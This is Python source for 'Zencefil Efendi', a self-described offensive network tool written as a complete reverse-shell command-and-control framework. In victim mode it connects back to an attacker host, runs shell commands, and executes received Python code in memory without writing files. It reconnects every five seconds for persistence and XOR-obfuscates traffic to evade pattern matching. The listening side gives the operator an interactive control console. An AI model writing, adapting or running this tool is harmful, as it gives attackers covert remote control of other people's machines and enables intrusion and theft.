#!/usr/bin/env python3
import sys
import socket
import argparse
import threading
import subprocess
import os

# ZENCEFIL EFENDI - OFANSIF SIBER GUVENLIK ARACI
# "Zeka, en gizli silahtır."

class ZNet:
    def __init__(self, args):
        self.args = args
        self.target = args.target
        self.port = args.port
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        # Simple rolling XOR key for obfuscation
        self.key = b'ZencefilEfendiSecretKey' 

    def xor_cipher(self, data, key):
        """Simple XOR obfuscation to bypass basic pattern matching."""
        if not self.args.secure:
            return data
        output = bytearray(len(data))
        for i in range(len(data)):
            output[i] = data[i] ^ key[i % len(key)]
        return bytes(output)

    def send(self, data):
        """Send data with optional obfuscation."""
        if isinstance(data, str):
            data = data.encode()
        encrypted = self.xor_cipher(data, self.key)
        try:
            self.socket.send(encrypted)
        except BrokenPipeError:
            pass

    def recv(self, size=4096):
        """Receive data with optional de-obfuscation."""
        try:
            data = self.socket.recv(size)
            if not data:
                return b""
            return self.xor_cipher(data, self.key)
        except ConnectionResetError:
            return b""

    def run(self):
        if self.args.listen:
            self.server_loop()
        else:
            self.client_loop()

    def client_loop(self):
        """
        VICTIM/CLIENT MODE: Connects to the attacker and waits for orders.
        Supports: Shell commands, Ghost Protocol (in-memory exec).
        """
        reconnect_delay = 5
        while True:
            try:
                self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.socket.connect((self.target, self.port))
                
                while True:
                    # 1. Receive order type or command
                    data = self.recv(4096)
                    if not data:
                        break
                    
                    command = data.decode().strip()
                    
                    if command.startswith("GHOST:"):
                        # In-memory execution
                        # Format: GHOST:<code_len>:<code_content>
                        try:
                            _, length, code = command.split(":", 2)
                            # If code is incomplete, keep reading
                            while len(code) < int(length):
                                code += self.recv(4096).decode()
                            
                            result = self.ghost_exec(code)
                            self.send(result)
                        except Exception as e:
                            self.send(f"Ghost Fail: {e}".encode())

                    elif command.lower() == "exit":
                        break
                        
                    elif command.startswith("cd "):
                        try:
                            target_dir = command[3:].strip()
                            os.chdir(target_dir)
                            self.send(f"Changed directory to {os.getcwd()}".encode())
                        except Exception as e:
                            self.send(f"Error changing directory: {e}".encode())
                            
                    else:
                        # Standard shell command
                        output = self.run_command(command)
                        self.send(output if output else b"Command executed (no output)")

                self.socket.close()
            except KeyboardInterrupt:
                break
            except Exception as e:
                # Silent fail and retry in production, but print for now
                 pass
            
            # Simple reconnect logic for persistence
            import time
            time.sleep(reconnect_delay)

    def ghost_exec(self, code_data):
        """
        GHOST PROTOCOL: Executes Python code received from the server directly in memory.
        No files are written to disk.
        """
        try:
            # Create a restricted global environment if needed, but for offensive tool we want full access
            exec_globals = globals().copy()
            # Capture stdout/stderr to send back to server
            import io
            from contextlib import redirect_stdout, redirect_stderr
            
            f = io.StringIO()
            with redirect_stdout(f), redirect_stderr(f):
                exec(code_data, exec_globals)
            
            output = f.getvalue()
            return output.encode() if output else b"[Ghost] Code executed successfully (no output)."
        except Exception as e:
            return f"[Ghost] Execution Error: {e}".encode()

    def server_loop(self):
        if not self.target:
            self.target = "0.0.0.0"

        self.socket.bind((self.target, self.port))
        self.socket.listen(5)
        
        if not self.args.quiet:
            print(f"[*] Zencefil Efendi dinleniyor {self.target}:{self.port}")

        while True:
            client_socket, addr = self.socket.accept()
            if not self.args.quiet:
                print(f"[*] Baglanti kabul edildi: {addr[0]}:{addr[1]}")
            
            # Pass the raw socket to the handler
            client_thread = threading.Thread(target=self.client_handler, args=(client_socket,))
            client_thread.start()

    def run_command(self, command):
        """Executes a command and returns the output."""
        command = command.strip()
        if not command:
            return b""

        try:
            output = subprocess.check_output(command, stderr=subprocess.STDOUT, shell=True)
        except subprocess.CalledProcessError as e:
            output = e.output
        except Exception as e:
            output = f"Komut calistirilamadi: {e}".encode()
        return output

    def interactive_console(self, client_sock, secure_send, secure_recv):
        """
        ATTACKER C2 CONSOLE: The master interface to control the bot.
        """
        print("\n[*] Haberlesme Kanali Acildi. Komut bekleniyor...")
        print("[*] Komutlar: 'shell', 'ghost <file>', 'upload <local> <remote>', 'exit'")
        
        while True:
            try:
                cmd = input("ZencefilEfendiC2> ").strip()
                if not cmd: continue
                
                if cmd == "shell":
                    print("[*] İnteraktif Shell Başlatılıyor (cikmak icin 'exit' yaz)...")
                    while True:
                        shell_cmd = input("Shell> ")
                        if shell_cmd == "exit": break
                        secure_send(client_sock, shell_cmd)
                        print(secure_recv(client_sock).decode())
                        
                elif cmd.startswith("ghost "):
                    # Ghost Protocol: Load local file, send content
                    try:
                        _, filename = cmd.split(" ", 1)
                        if os.path.exists(filename):
                            with open(filename, "r") as f:
                                code = f.read()
                            # Protocol: GHOST:<len>:<code>
                            payload = f"GHOST:{len(code)}:{code}"
                            secure_send(client_sock, payload)
                            print("[*] Hayalet Modul Gonderildi. Sonuc bekleniyor...")
                            print(secure_recv(client_sock).decode())
                        else:
                            print(f"[!] Hata: Dosya bulunamadi: {filename}")
                    except Exception as e:
                        print(f"[!] Ghost Hatasi: {e}")

                elif cmd.startswith("upload "):
                    # Custom upload protocol needs to be implemented in agent or via shell
                    # For now, let's just use the shell's echo method or implement upload later properly
                    print("[!] Upload henuz GHOST protokolune tam entegre degil. Shell modunu kullanin.")
                
                elif cmd == "exit":
                    secure_send(client_sock, "exit")
                    break
                else:
                    # Single command execution fallback
                    secure_send(client_sock, cmd)
                    print(secure_recv(client_sock).decode())
                    
            except KeyboardInterrupt:
                break
        
        client_sock.close()

    def client_handler(self, client_sock):
        # Wrapper helpers for encryption
        def secure_send(sock, data):
            if isinstance(data, str):
                data = data.encode()
            if self.args.secure:
                encoded = bytearray(len(data))
                for i in range(len(data)):
                    encoded[i] = data[i] ^ self.key[i % len(self.key)]
                sock.send(bytes(encoded))
            else:
                sock.send(data)

        def secure_recv(sock):
            try:
                data = sock.recv(4096 * 4) # Large buffer for outputs
                if self.args.secure and data:
                    decoded = bytearray(len(data))
                    for i in range(len(data)):
                        decoded[i] = data[i] ^ self.key[i % len(self.key)]
                    return bytes(decoded)
                return data
            except:
                return b""

        # In Listen mode, we instantly drop to interactive console
        if self.args.listen:
            self.interactive_console(client_sock, secure_send, secure_recv)
            return

        # Legacy logic (if used as one-off client) is handled by interactive console mostly now
        # But for backward compatibility with simple 'execute' args without listen
        if self.args.upload:
             # re-implement upload logic for non-interactive mode if needed, 
             # but strictly speaking, the unified C2 console is better.
             # For now, let's close if not listening, as znet is designed as C2 or Agent.
             pass
        
        client_sock.close()

def main():
    parser = argparse.ArgumentParser(description="Zencefil Efendi - Offensive Network Tool")
    parser.add_argument("-t", "--target", help="Hedef IP")
    parser.add_argument("-p", "--port", type=int, help="Hedef Port")
    parser.add_argument("-l", "--listen", action="store_true", help="Dinleme Modu")
    parser.add_argument("-e", "--execute", help="Baglanti saglaninca calistirilacak dosya")
    parser.add_argument("-c", "--command-shell", action="store_true", help="Komut satiri baslat")
    parser.add_argument("-u", "--upload", help="Dosya yukleme hedef yolu")
    parser.add_argument("--secure", action="store_true", help="Trafik sifreleme (XOR) kullan")
    parser.add_argument("--quiet", action="store_true", help="Sessiz mod (Banner yok)")
    
    args = parser.parse_args()

    # Zencefilefendi Banner
    if not args.quiet:
        print(r"""
    ███████╗███████╗███╗   ██╗ ██████╗███████╗███████╗██╗██╗     
    ╚══███╔╝██╔════╝████╗  ██║██╔════╝██╔════╝██╔════╝██║██║     
      ███╔╝ █████╗  ██╔██╗ ██║██║     █████╗  █████╗  ██║██║     
     ███╔╝  ██╔══╝  ██║╚██╗██║██║     ██╔══╝  ██╔══╝  ██║██║     
    ███████╗███████╗██║ ╚████║╚██████╗███████╗██║     ██║███████╗
    ╚══════╝╚══════╝╚═╝  ╚═══╝ ╚═════╝╚══════╝╚═╝     ╚═╝╚══════╝
        EFENDI EDITION v2.0 - Offensive Security Framework
        """)

    if not args.target and not args.listen:
        parser.print_help()
        sys.exit(0)
        
    znet = ZNet(args)
    znet.run()

if __name__ == "__main__":
    main()
